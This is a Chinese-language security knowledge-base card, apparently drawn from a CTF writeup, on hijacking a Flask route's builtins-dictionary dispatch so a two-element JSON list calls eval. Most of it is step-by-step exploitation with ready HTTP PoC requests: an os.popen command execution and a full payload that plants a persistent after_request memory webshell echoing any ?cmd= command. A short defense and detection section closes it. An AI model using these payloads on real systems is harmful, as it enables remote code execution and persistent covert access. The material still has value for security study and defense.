---
id: web-python-framework-builtins-dispatch-eval-flask-memshell
title: 内置函数字典分发劫持：用户可控列表使 functions[func](args) 调用 eval，结合 after_request 注册表植入命令回显内存马
type: scenario
domain: web
path: web/python/framework
technique: builtins-dict-dispatch-eval-hook-memshell
tags:
- web
- python
- flask
- eval
- rce
- memshell
- after_request
- dispatch
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1127
  verified_at: '2026-12-13T07:12:29+08:00'
  notes: 已对照原文全文及4张截图核对，stack.extend劫持functions[func](args)为eval、after_request内存马payload与图04 env回显一致，无比赛名无flag泄漏
url: /docs/web/python/framework/web-python-framework-builtins-dispatch-eval-flask-memshell/
draft: false
kb_aliases:
- functions[func](args) 劫持
- 内置函数字典分发绕过
- stack.extend 任意内置函数调用
- 白名单函数调用变 eval
- Flask 内存马植入
---

## 一句话结论

路由把用户 JSON 数组 `name` 直接 `extend` 进固定栈 `['print']`，再以"最后一个元素作参数、倒数第二个作函数名"的方式在 `__builtins__.__dict__` 里取函数调用（`functions[func](args)`）：传入 `["eval", "<代码>"]` 就会弹出 `eval` 作为被调函数、`<代码>` 作为参数，把本意是 `print(用户输入)` 的白名单分发变成任意 Python 代码执行；再用 `eval` 往 `app.after_request_funcs` 注册表追加一个钩子，即可获得每个请求自动执行命令并回显的进程内内存马。

## 原理

- **本意与实现的偏差**：代码先 `stack = ['print']`、`stack.extend(name)`，然后 `args = stack.pop()`、`func = stack.pop()`、`functions[func](args)`。设计意图是用户只传一个元素 `name=[x]` 时栈为 `['print', x]`，弹出 `args=x`、`func='print'`，即 `print(x)`。但程序没有限制 `name` 的长度与内容，两个元素时被弹出的 `func` 就成了用户给的值。
- **分发目标是大全字典**：`functions = globals()['__builtins__'].__dict__`，里面不只有 `print`，还有 `eval`、`exec`、`compile`、`__import__`、`open`、`getattr` 等；唯一的准入检查是 `name` 非空。因此 `["eval", code]` 等价于 `eval(code)`，`["exec", code]`、`["__import__", "os"]` 同理。
- **为什么能直接落内存马**：`eval` 在 Flask 请求上下文里执行，代码里可直接访问 `flask`/`request`（`__import__('flask')`）；Flask 的 `app.after_request_funcs` 是一个 `defaultdict(list)`，用 `setdefault(None, []).append(lambda resp: ...)` 注册的钩子会在之后每个请求结束时执行。钩子里的 lambda 引用全局 `CmdResp`，条件中的 `exec(...) == None`（exec 返回 None）先执行命令并把结果封成 Response 存入全局，再返回 `CmdResp`，于是 `GET /pwn?cmd=<命令>` 直接回显命令输出。该注册表与钩子行为与既有内存马卡完全一致，本卡的新意只在"如何拿到 eval"。
- **为什么黑名单式防护常失效**：只要 dispatch 过程中出现"用户输入直接作为被调函数名/键"的形态，任何内置函数都可能被触达；即使应用只期望 `print`，`__builtins__` 的完整性也保证了逃逸面。

## 触发条件

- Web 路由把用户可控的 JSON 数组/字符串列表扩展进一个栈或序列，并以"取自该序列的元素"作为函数名去索引 `__builtins__`/`globals()` 等函数字典调用。
- 代码没有长度/元素白名单校验（或不校验第二个元素），也没有限制可调函数集合。
- 函数调用结果即使不回显，也可通过副作用（注册钩子、写文件、外带）完成利用；能访问 Python 对象（Flask 请求上下文）时即可注册内存马。

## 利用步骤

1. 审计路由逻辑，确认 `stack = [...固定元素] + user_list`、`args=pop()`、`func=pop()`、`functions[func](args)` 的取值顺序，且 `functions` 来自 `__builtins__.__dict__`。
2. 构造两元素数组，第一个为要调用的内置函数名（如 `eval`），第二个为参数（Python 代码字符串）：
   ```json
   {"name": ["eval", "__import__('os').popen('id').read()"]}
   ```
   若路由不回显返回值，改用带副作用的代码（如下一步的钩子注册）。
3. 用 `eval` 注册 after_request 内存马（原文 payload）：
   ```json
   {"name": ["eval", "app.after_request_funcs.setdefault(None, []).append(lambda resp: CmdResp if request.args.get('cmd') and exec(\"global CmdResp;CmdResp=__import__('flask').make_response(__import__('os').popen(request.args.get('cmd')).read())\")==None else resp)"]}
   ```
4. 之后任意请求带上 `?cmd=<命令>` 即可回显，例如 `GET /pwn?cmd=env`；钩子常驻进程内存，重启前持续有效。
5. 若目标环境有长度/WAF 限制，可拆成多次 eval：先 `global` 定义函数，再注册；或用 `exec` + `compile` 编码 payload。

## PoC

最小任意代码执行：

```http
POST /pwn HTTP/1.1
Host: target
Content-Type: application/json

{"name": ["eval", "__import__('os').popen('id').read()"]}
```

内存马注册（原文实测）：

```http
POST /pwn HTTP/1.1
Host: target
Content-Type: application/json

{"name":["eval","app.after_request_funcs.setdefault(None, []).append(lambda resp: CmdResp if request.args.get('cmd') and exec(\"global CmdResp;CmdResp=__import__('flask').make_response(__import__('os').popen(request.args.get('cmd')).read())\")==None else resp)"]}
```

随后：

```http
GET /pwn?cmd=env HTTP/1.1
Host: target
```

响应体为 `env` 命令输出（原文截图含全部环境变量）。

## 变体与关联

- 变体：函数名字典可换成 `getattr(__import__(module), name)`、`globals()[name]`、`getattr(builtins, name)` 等，只要用户能控制被调名，结论相同；被调函数换成 `exec`、`compile`、`__import__`、`open` 可完成执行/导入/写文件。
- 变体：路由若把返回值直接回显，`["eval","<表达式>"]` 即为一条表达式求值通道；若不回显，用钩子/文件/网络副作用。
- 关联 [[web-python-framework-flask-hook-registry-memshell]]：after_request/before_request 等钩子注册表内存马的原理与参数约定；本卡补充"无 SSTI 时如何经函数分发拿到 eval"。
- 关联 [[web-python-framework-flask-main-module-app-add-url-route-echo]]：另一种拿到 eval 后注册路由式回显的形态。
- 边界：`__builtins__` 在模块中是 dict 或 module 取决于上下文（本例为 dict）；若应用做了严格的可调函数白名单（如 `{"print": print}`），本手法不成立。

## 检测与防御

- 防御：永远不要用用户输入索引函数字典；用显式白名单映射（`{"print": print}`）并校验参数结构；拒绝列表元素数量/类型不符的请求。
- 检测：请求体中出现 `eval`、`exec`、`__import__`、`after_request_funcs` 等关键字；JSON 数组长度异常；短时间内 POST 后紧接带 `cmd` 参数的 GET（钩子上线特征）。
- 代码审计特征：`__builtins__`/`globals()` 作为可调用对象字典被用户可影响的值索引，是高风险动态分发模式。
